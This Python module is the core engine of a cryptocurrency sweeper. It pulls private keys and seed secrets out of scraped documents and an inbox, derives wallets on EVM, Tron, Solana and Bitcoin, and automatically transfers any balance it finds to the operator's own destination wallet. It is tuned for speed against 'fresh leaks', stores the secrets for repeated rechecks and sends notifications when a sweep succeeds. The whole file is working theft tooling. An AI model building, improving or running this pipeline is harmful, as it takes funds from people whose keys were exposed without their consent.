import logging
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

from .chains import btc as btc_chain
from .chains import evm as evm_chain
from .chains import solana as solana_chain
from .chains import tron as tron_chain
from .config import EVM_CHAINS, make_evm_chain_config
from .derive import derive
from .extract import extract
from .models import (
    STATUS_DRY_RUN, STATUS_EMPTY, STATUS_ERROR, STATUS_PENDING, STATUS_SWEPT, STATUS_UNSWEEPABLE, SweepResult,
)
from .net import make_session
from .notify import Notifier, explorer_url

log = logging.getLogger("sweeper.engine")

ACTIVE_STATUSES = ("funded", "dry_run", "pending", "error")


def _fmt_raw(amount_raw, decimals):
    try:
        amount_raw, decimals = int(amount_raw), int(decimals or 0)
    except Exception:  # noqa: BLE001
        return str(amount_raw)
    if decimals <= 0:
        return str(amount_raw)
    neg = amount_raw < 0
    s = str(abs(amount_raw)).rjust(decimals + 1, "0")
    whole, frac = s[:-decimals], s[-decimals:].rstrip("0")
    sign = "-" if neg else ""
    return "%s%s.%s" % (sign, whole, frac) if frac else "%s%s" % (sign, whole)


EVM_CHAIN_NAMES = tuple(EVM_CHAINS.keys())


def _dest_key(chain):
    if chain in EVM_CHAIN_NAMES:
        return "evm"
    if chain == "bitcoin":
        return "btc"
    return chain


def _clip_title(detail, n=90):
    """Short human summary for a notification title: first result 'chain SYMBOL amount'."""
    first = (detail or "").split(";")[0].strip()
    first = " ".join(first.split())
    return first if len(first) <= n else first[: n - 1] + "…"


class Engine:
    def __init__(self, cfg, db, session=None, notifier=None):
        self.cfg = cfg
        self.db = db
        self.session = session or make_session()
        self.dry_run = bool(cfg.get("dry_run", True))
        self.dest = cfg["destinations"]
        self.evm_cfg = cfg.get("evm") or {}
        self.tron_cfg = cfg.get("tron") or {}
        self.sol_cfg = cfg.get("solana") or {}
        self.btc_cfg = dict(cfg.get("btc") or {})
        self.btc_cfg["_timeout"] = cfg.get("http_timeout", 25)
        self.timeout = cfg.get("http_timeout", 25)
        self.evm_specs = make_evm_chain_config(cfg) if self.evm_cfg.get("enabled", True) else {}
        self.evm_chains = {
            name: evm_chain.EvmChain(name, spec, self.session, timeout=self.timeout)
            for name, spec in self.evm_specs.items()
        }
        self.notifier = notifier if notifier is not None else Notifier(cfg, db)
        self.cycle_candidates = 0
        # Speed: every (account x chain) check runs as its own task on a shared pool, and
        # candidates within a document are evaluated concurrently as well.
        self.chain_workers = max(1, int(cfg.get("chain_workers", 16) or 16))
        self.candidate_workers = max(1, int(cfg.get("candidate_workers", 2) or 2))
        self._chain_pool = None
        self._priority_chain_pool = None
        self._cand_pool = None
        self._pool_lock = threading.Lock()
        self._cap_lock = threading.Lock()
        # Inbox candidates are evaluated on a dedicated chain pool so background
        # rechecks / scraped documents can never delay an urgent sweep.
        self._tls = threading.local()

    def _is_priority(self):
        return bool(getattr(self._tls, "priority", False))

    def _get_chain_pool(self):
        if self._is_priority():
            if self._priority_chain_pool is None:
                with self._pool_lock:
                    if self._priority_chain_pool is None:
                        self._priority_chain_pool = ThreadPoolExecutor(
                            max_workers=self.chain_workers, thread_name_prefix="pchain")
            return self._priority_chain_pool
        if self._chain_pool is None:
            with self._pool_lock:
                if self._chain_pool is None:
                    self._chain_pool = ThreadPoolExecutor(max_workers=self.chain_workers, thread_name_prefix="chain")
        return self._chain_pool

    def _get_cand_pool(self):
        if self._cand_pool is None:
            with self._pool_lock:
                if self._cand_pool is None:
                    self._cand_pool = ThreadPoolExecutor(max_workers=self.candidate_workers, thread_name_prefix="cand")
        return self._cand_pool

    def shutdown(self):
        for attr in ("_chain_pool", "_priority_chain_pool", "_cand_pool"):
            pool = getattr(self, attr, None)
            if pool is not None:
                try:
                    pool.shutdown(wait=False)
                except Exception:  # noqa: BLE001
                    pass
                setattr(self, attr, None)

    # ------------------------------------------------------------------ checks
    def _is_dest(self, account):
        d = self.dest.get(account.family)
        if not d:
            return False
        if account.family == "evm":
            return account.address.lower() == d.lower()
        return account.address == d

    def check_account(self, account, session=None, chains=None):
        """Check one derived account on its family's chains. Returns list[SweepResult]."""
        if self._is_dest(account):
            return []
        session = session or self.session
        chains = self.evm_chains if chains is None else chains
        results = []
        try:
            if account.family == "evm":
                for _name, chain in chains.items():
                    results.extend(evm_chain.check_and_sweep(
                        chain, account.key, self.dest["evm"], self.evm_cfg, chain.spec, dry_run=self.dry_run))
            elif account.family == "tron":
                if self.tron_cfg.get("enabled", True):
                    results.extend(tron_chain.check_and_sweep(
                        account.key, self.dest["tron"], self.tron_cfg, dry_run=self.dry_run))
            elif account.family == "solana":
                if self.sol_cfg.get("enabled", True):
                    results.extend(solana_chain.check_and_sweep(
                        session, account, self.dest["solana"], self.sol_cfg, dry_run=self.dry_run))
            elif account.family == "btc":
                if self.btc_cfg.get("enabled", True):
                    results.extend(btc_chain.check_and_sweep(
                        session, account, self.dest["btc"], self.btc_cfg, dry_run=self.dry_run))
        except Exception as e:  # noqa: BLE001
            results.append(SweepResult(
                account.family, "native", account.family.upper(), 0, account.address, 0, STATUS_ERROR,
                detail="check failed: %s" % str(e)[:200],
            ))
        return results

    def _check_account_worker(self, account):
        """Worker-thread entry: each thread gets its own HTTP session and chain objects."""
        local = make_session()
        chains = {
            name: evm_chain.EvmChain(name, spec, local, timeout=self.timeout)
            for name, spec in self.evm_specs.items()
        }
        return self.check_account(account, session=local, chains=chains)

    def _run_chain_task(self, account, family, chain_name=None):
        """One (account x chain) check in its own thread with a private HTTP session."""
        local = make_session()
        try:
            if family == "evm":
                spec = self.evm_specs[chain_name]
                chain = evm_chain.EvmChain(chain_name, spec, local, timeout=self.timeout,
                                           receipt_timeout=self.evm_cfg.get("receipt_timeout", 60))
                return evm_chain.check_and_sweep(
                    chain, account.key, self.dest["evm"], self.evm_cfg, chain.spec, dry_run=self.dry_run)
            if family == "tron":
                return tron_chain.check_and_sweep(account.key, self.dest["tron"], self.tron_cfg, dry_run=self.dry_run)
            if family == "solana":
                return solana_chain.check_and_sweep(local, account, self.dest["solana"], self.sol_cfg, dry_run=self.dry_run)
            if family == "btc":
                return btc_chain.check_and_sweep(local, account, self.dest["btc"], self.btc_cfg, dry_run=self.dry_run)
        except Exception as e:  # noqa: BLE001
            return [SweepResult(
                chain_name if family == "evm" else family, "native", family.upper(), 0, account.address, 0,
                STATUS_ERROR, detail="check failed: %s" % str(e)[:200],
            )]
        return []

    # High-liquidity EVM chains are queued first so a fresh leak starts sweeping there
    # immediately instead of waiting behind rarely-funded long-tail chains.
    PRIORITY_EVM_CHAINS = ("ethereum", "base", "bsc", "arbitrum", "optimism", "polygon", "avalanche")

    def _check_accounts_parallel(self, accounts, on_result=None):
        """Run every (account, chain) check as an independent pool task for minimum latency.

        Queue order: single-chain families (Solana, TRON, Bitcoin) first, then EVM chains
        with high-liquidity chains first (all accounts per chain together), then the long tail.
        Results are collected in completion order; `on_result` is called as each task lands so
        urgent sweep alerts fire before slow chain checks finish.
        """
        non_evm = []
        evm_by_chain = {}
        for account in accounts:
            if self._is_dest(account):
                continue
            if account.family == "evm":
                if self.evm_cfg.get("enabled", True):
                    for name in self.evm_specs:
                        evm_by_chain.setdefault(name, []).append(account)
            elif account.family == "tron":
                if self.tron_cfg.get("enabled", True):
                    non_evm.append((account, "tron", None))
            elif account.family == "solana":
                if self.sol_cfg.get("enabled", True):
                    non_evm.append((account, "solana", None))
            elif account.family == "btc":
                if self.btc_cfg.get("enabled", True):
                    non_evm.append((account, "btc", None))
        non_evm.sort(key=lambda t: 0 if t[1] == "solana" else 1)
        evm_order = [n for n in self.PRIORITY_EVM_CHAINS if n in evm_by_chain]
        evm_order += [n for n in evm_by_chain if n not in self.PRIORITY_EVM_CHAINS]
        tasks = list(non_evm)
        for name in evm_order:
            for account in evm_by_chain[name]:
                tasks.append((account, "evm", name))
        if not tasks:
            return []
        pool = self._get_chain_pool()
        futures = [pool.submit(self._run_chain_task, acct, fam, name) for acct, fam, name in tasks]
        results = []
        for fut in as_completed(futures):
            try:
                res = fut.result()
            except Exception as e:  # noqa: BLE001
                log.warning("chain check task failed: %s", str(e)[:160])
                continue
            for r in res:
                if on_result is not None:
                    try:
                        on_result(r)
                    except Exception as e:  # noqa: BLE001
                        log.debug("result hook failed: %s", str(e)[:120])
            results.extend(res)
        return results

    @staticmethod
    def _aggregate(results):
        """Pick a candidate-level status summarising all chain results."""
        if any(r.status == STATUS_DRY_RUN and r.amount_raw > 0 for r in results):
            return "dry_run"
        if any(r.amount_raw > 0 and r.status in (STATUS_PENDING, STATUS_ERROR) for r in results):
            return "funded"
        if any(r.status == STATUS_SWEPT for r in results):
            return "swept"
        if any(r.amount_raw > 0 and r.status == STATUS_UNSWEEPABLE for r in results):
            return "unswepable"
        if any(r.status == STATUS_ERROR for r in results):
            return "error"
        return "empty"

    def _evaluate(self, fp, kind, secret, source, ref):
        """Derive, check and (if live) sweep all accounts for one secret. Never logs the secret."""
        try:
            accounts = derive(kind, secret)
        except Exception as e:  # noqa: BLE001
            self.db.set_candidate_status(fp, "invalid", "derive failed: %s" % str(e)[:200])
            self.db.add_run(source, ref, fp, kind, "invalid", str(e)[:300])
            log.info("candidate %s kind=%s invalid: %s", fp[:12], kind, str(e)[:120])
            return []

        results = self._check_accounts_parallel(
            accounts, on_result=lambda r: self._notify_single_sweep(fp, r))

        status = self._aggregate(results)
        prev_status = (self.db.get_candidate(fp) or {}).get("status")
        dest = self.dest
        interesting = [r for r in results if r.status != STATUS_EMPTY]
        parts = []
        for r in interesting:
            d = dest.get(_dest_key(r.chain), "")
            parts.append("%s %s %s %s (%s) [%s] %s" % (
                r.chain, r.symbol, r.format_amount(), r.status, r.address, r.detail, ("tx=" + r.txid) if r.txid else ""))
            self.db.add_tx(fp, r.chain, r.asset, r.symbol, r.txid, r.address, d, r.amount_raw, r.status, r.detail,
                           decimals=r.decimals)
        detail = "; ".join(parts)[:1000]
        self.db.set_candidate_status(fp, status, detail)
        self.db.add_run(source, ref, fp, kind, status, detail)
        if status == "empty":
            log.info("candidate %s kind=%s: no funds on %d account(s)", fp[:12], kind, len(accounts))
        else:
            log.info("candidate %s kind=%s -> %s: %s", fp[:12], kind, status, detail[:400])
        try:
            self._notify_evaluation(fp, kind, source, ref, prev_status, status, detail, results)
        except Exception as e:  # noqa: BLE001
            log.warning("notification hook failed: %s", type(e).__name__)
        return results

    # ------------------------------------------------------------ notifications
    def _notify_single_sweep(self, fp, r):
        """Notify a confirmed/pending sweep immediately (deduped, so the final evaluation
        pass does not send it twice). Called as soon as a chain task completes."""
        n = self.notifier
        if not n.enabled:
            return
        events = n.events
        if r.status == STATUS_SWEPT and r.amount_raw > 0 and events.get("sweep", True):
            log.info("candidate %s sweep confirmed on %s: %s %s tx=%s", fp[:12], r.chain,
                     r.format_amount(), r.symbol, r.txid or "")
            url = explorer_url(self.cfg, r.chain, r.txid)
            amount = r.format_amount()
            subject = "%s %s on %s" % (amount, r.symbol, r.chain)
            msg = ("Swept %s %s on %s\nfrom: %s\nto: %s\ntx: %s" % (
                amount, r.symbol, r.chain, r.address, self.dest.get(_dest_key(r.chain), ""), r.txid or "(n/a)"))
            n.notify("sweep", "Sweep confirmed: " + subject, msg, url=url, priority=5, tags=["moneybag"],
                     click=url, dedupe_key="sweep:%s:%s:%s:%s" % (fp, r.chain, r.asset, r.txid or r.amount_raw))
        elif r.status == STATUS_PENDING and r.txid and r.amount_raw > 0 and events.get("sweep_pending", True):
            log.info("candidate %s sweep broadcast on %s: %s %s tx=%s", fp[:12], r.chain,
                     r.format_amount(), r.symbol, r.txid)
            url = explorer_url(self.cfg, r.chain, r.txid)
            amount = r.format_amount()
            subject = "%s %s on %s" % (amount, r.symbol, r.chain)
            msg = ("Broadcast sweep of %s %s on %s; awaiting confirmation.\nfrom: %s\ntx: %s\n%s" % (
                amount, r.symbol, r.chain, r.address, r.txid, r.detail or ""))
            n.notify("sweep_pending", "Sweep broadcast (pending): " + subject, msg, url=url, priority=4,
                     tags=["hourglass"], click=url, dedupe_key="txpending:%s:%s:%s" % (fp, r.chain, r.txid))

    def _notify_evaluation(self, fp, kind, source, ref, prev_status, status, detail, results):
        n = self.notifier
        if not n.enabled:
            return
        events = n.events
        for r in results:
            self._notify_single_sweep(fp, r)
        if events.get("funded", True) and status == "funded" and prev_status != "funded":
            # A candidate became funded and still needs action (below gas / pending token sweep / etc.).
            n.notify("funded", "Funds detected (pending sweep): %s" % _clip_title(detail),
                     "Candidate %s (%s) has funds not yet swept:\n%s\nsource: %s" % (
                         fp[:12], kind, detail[:600], ref or source),
                     priority=4, tags=["mag"])
        if events.get("error", False) and status == "error" and prev_status != "error":
            n.notify("error", "Candidate check error: %s" % fp[:12],
                     "Checking candidate %s (%s) hit an error:\n%s" % (fp[:12], kind, detail[:600]),
                     priority=3, tags=["warning"])

    def check_destination_balances(self, notify=True):
        """Read-only monitor of the destination wallet on every chain.

        Compares against the previous snapshot and notifies when new funds arrive
        (the destination is a hot wallet, so arrivals should be moved out quickly).
        Returns the current snapshot dict.
        """
        snap = {}
        dest = self.dest

        def add(chain, asset, symbol, decimals, raw):
            if raw and int(raw) > 0:
                snap["%s|%s" % (chain, asset)] = {
                    "chain": chain, "asset": asset, "symbol": symbol,
                    "decimals": int(decimals), "amount_raw": str(int(raw)),
                }

        # Every chain is checked in parallel (read-only, each with its own HTTP session).
        def check_evm(name):
            local = make_session()
            chain = evm_chain.EvmChain(name, self.evm_specs[name], local, timeout=self.timeout)
            try:
                native, toks = chain.get_balances(dest["evm"], include_tokens=bool(self.evm_cfg.get("sweep_tokens", True)))
                add(name, "native", chain.spec.get("native_symbol", name.upper()), 18, native)
                for sym, token, bal in toks:
                    add(name, token, sym, chain.token_decimals(token), bal)
            except Exception as e:  # noqa: BLE001
                log.debug("destination balance check failed on %s: %s", name, str(e)[:120])

        def check_tron():
            try:
                import requests
                acct = tron_chain._account_info(requests.Session(), self.tron_cfg, dest["tron"], timeout=self.timeout)
                add("tron", "native", "TRX", 6, int((acct or {}).get("balance", 0) or 0))
                usdt_contract = self.tron_cfg.get("usdt_contract")
                for item in (acct or {}).get("trc20") or []:
                    if isinstance(item, dict) and usdt_contract in item:
                        add("tron", usdt_contract, "USDT", 6, int(item.get(usdt_contract, 0) or 0))
            except Exception as e:  # noqa: BLE001
                log.debug("destination balance check failed on tron: %s", str(e)[:120])

        def check_solana():
            try:
                r = solana_chain._rpc(self.sol_cfg["rpc"], "getBalance", [dest["solana"]])
                add("solana", "native", "SOL", 9, int((r or {}).get("value", 0) or 0))
                for t in solana_chain._collect_token_accounts(self.sol_cfg["rpc"], dest["solana"], 50):
                    if t["amount"] > 0:
                        sym = "WSOL" if t["mint"] == solana_chain.WSOL_MINT else "SPL"
                        add("solana", t["mint"], sym, t["decimals"], t["amount"])
            except Exception as e:  # noqa: BLE001
                log.debug("destination balance check failed on solana: %s", str(e)[:120])

        def check_btc():
            try:
                import requests
                bal = btc_chain.get_balance(requests.Session(), self.btc_cfg, dest["btc"])
                add("bitcoin", "native", "BTC", 8, bal)
            except Exception as e:  # noqa: BLE001
                log.debug("destination balance check failed on bitcoin: %s", str(e)[:120])

        tasks = []
        if self.evm_cfg.get("enabled", True):
            for name in self.evm_specs:
                tasks.append(lambda n=name: check_evm(n))
        if self.tron_cfg.get("enabled", True):
            tasks.append(check_tron)
        if self.sol_cfg.get("enabled", True) and (self.sol_cfg.get("rpc") or []):
            tasks.append(check_solana)
        if self.btc_cfg.get("enabled", True):
            tasks.append(check_btc)
        if tasks:
            with ThreadPoolExecutor(max_workers=len(tasks), thread_name_prefix="dest") as ex:
                for f in [ex.submit(t) for t in tasks]:
                    try:
                        f.result()
                    except Exception:  # noqa: BLE001
                        pass

        prev = self.db.kv_get("dest_balances", {}) or {}
        prev_ts = self.db.kv_get("dest_balances_ts")
        if prev_ts is not None and notify and self.notifier.events.get("destination", True):
            for key, cur in snap.items():
                old = int((prev.get(key) or {}).get("amount_raw", 0) or 0)
                new = int(cur["amount_raw"])
                if new > old:
                    delta = new - old
                    url = ""
                    if cur["chain"] == "bitcoin":
                        url = "https://mempool.space/address/" + dest["btc"]
                    elif cur["chain"] == "solana":
                        url = "https://solscan.io/account/" + dest["solana"]
                    elif cur["chain"] == "tron":
                        url = "https://tronscan.org/#/address/" + dest["tron"]
                    elif cur["chain"] in EVM_CHAIN_NAMES:
                        from .config import EVM_CHAINS
                        tpl = (EVM_CHAINS.get(cur["chain"]) or {}).get("explorer_tx") or ""
                        if "/tx/" in tpl:
                            url = tpl.split("/tx/")[0] + "/address/" + dest["evm"]
                    d_amt = _fmt_raw(delta, cur["decimals"])
                    new_amt = _fmt_raw(new, cur["decimals"])
                    self.notifier.notify(
                        "destination", "Destination received +%s %s on %s" % (d_amt, cur["symbol"], cur["chain"]),
                        "The sweep destination wallet balance changed: +%s %s (now %s %s).\n"
                        "Hot wallet - consider moving surplus to cold storage." % (
                            d_amt, cur["symbol"], new_amt, cur["symbol"]),
                        url=url, priority=5, tags=["inbox_tray"], click=url,
                        dedupe_key="dest:%s:%d->%d" % (key, old, new))
        self.db.kv_set("dest_balances", snap)
        self.db.kv_set("dest_balances_ts", int(time.time()))
        return snap

    # ---------------------------------------------------------------- pipeline
    def handle_secret(self, kind, secret, source, ref):
        fp = fp_of(kind, secret)
        now = int(time.time())
        row = self.db.get_candidate(fp)
        if row is not None:
            # Already known: refresh provenance, recheck only when due.
            self.db.touch_candidate(fp, kind, source, ref)
            if source == "recheck":
                return
            due = self._is_due(row, now)
            if not due:
                return
            stored_kind, stored_secret = self.db.get_secret(fp)
            if stored_secret:
                kind, secret = stored_kind, stored_secret
            else:
                self.db.set_secret(fp, kind, secret)
            self._evaluate(fp, kind, secret, "recheck", ref)
            return
        self.db.touch_candidate(fp, kind, source, ref)
        self.db.set_secret(fp, kind, secret)
        self._evaluate(fp, kind, secret, source, ref)

    def _is_due(self, row, now):
        if row.get("last_checked") is None:
            return True
        age = now - int(row["last_checked"])
        if row.get("status") in ACTIVE_STATUSES:
            return age >= int(self.cfg.get("recheck_active_after", 600))
        return age >= int(self.cfg.get("recheck_empty_after", 7 * 24 * 3600))

    def process_doc(self, doc, priority=False):
        max_per_doc = int(self.cfg.get("max_candidates_per_doc", 60))
        secrets = extract(doc.text, max_candidates=max_per_doc)
        if not secrets:
            return 0
        pick = []
        # Inbox documents are urgent: evaluate immediately without per-cycle caps so a
        # swept opportunity is never dropped because scraped docs used up the budget.
        if not priority:
            cap = int(self.cfg.get("max_candidates_per_cycle", 200))
            with self._cap_lock:
                for sec in secrets:
                    if self.cycle_candidates >= cap:
                        log.warning("per-cycle candidate cap (%d) reached; remaining candidates in %s will be skipped", cap, doc.ref)
                        break
                    self.cycle_candidates += 1
                    pick.append(sec)
        else:
            pick = list(secrets)
        if not pick:
            return 0
        if priority:
            # Evaluate in this thread on the dedicated priority chain pool.
            prev = getattr(self._tls, "priority", False)
            self._tls.priority = True
            try:
                for sec in pick:
                    self.handle_secret(sec.kind, sec.secret, doc.source, doc.ref)
            finally:
                self._tls.priority = prev
            if not prev:
                self.cycle_candidates += len(pick)
            return len(pick)
        if len(pick) == 1 or self.candidate_workers <= 1:
            for sec in pick:
                self.handle_secret(sec.kind, sec.secret, doc.source, doc.ref)
            return len(pick)
        pool = self._get_cand_pool()
        futures = [pool.submit(self.handle_secret, sec.kind, sec.secret, doc.source, doc.ref) for sec in pick]
        for f in futures:
            try:
                f.result()
            except Exception as e:  # noqa: BLE001
                log.warning("candidate worker failed: %s", str(e)[:160])
        return len(pick)

    def recheck_due(self):
        batch = int(self.cfg.get("recheck_batch", 25))
        cap = int(self.cfg.get("max_candidates_per_cycle", 200))
        now = int(time.time())
        due = self.db.due_candidates(
            now, int(self.cfg.get("recheck_active_after", 600)),
            int(self.cfg.get("recheck_empty_after", 7 * 24 * 3600)), batch)
        work = []
        with self._cap_lock:
            for fp in due:
                if self.cycle_candidates >= cap:
                    break
                self.cycle_candidates += 1
                work.append(fp)
        if not work:
            return 0

        def one(fp):
            kind, secret = self.db.get_secret(fp)
            if not secret:
                self.db.set_candidate_status(fp, "error", "stored secret unavailable for recheck")
                return
            row = self.db.get_candidate(fp) or {}
            log.info("recheck candidate %s (previous status=%s)", fp[:12], row.get("status"))
            self._evaluate(fp, kind, secret, "recheck", row.get("ref") or "")

        if len(work) == 1 or self.candidate_workers <= 1:
            for fp in work:
                one(fp)
        else:
            pool = self._get_cand_pool()
            futures = [pool.submit(one, fp) for fp in work]
            for f in futures:
                try:
                    f.result()
                except Exception as e:  # noqa: BLE001
                    log.warning("recheck worker failed: %s", str(e)[:160])
        return len(work)


def fp_of(kind, secret):
    from .extract import fingerprint
    return fingerprint(kind, secret)
